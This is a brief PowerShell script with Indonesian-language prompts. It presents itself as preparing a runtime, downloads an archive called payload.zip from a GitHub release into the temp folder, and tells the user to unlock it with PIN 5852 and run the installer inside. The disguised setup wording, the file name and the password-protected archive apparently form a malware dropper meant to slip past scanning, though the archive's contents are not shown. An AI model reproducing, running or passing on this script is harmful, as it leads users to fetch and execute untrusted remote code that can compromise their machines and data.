$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-ma.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/franemab/peroxy-ma/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
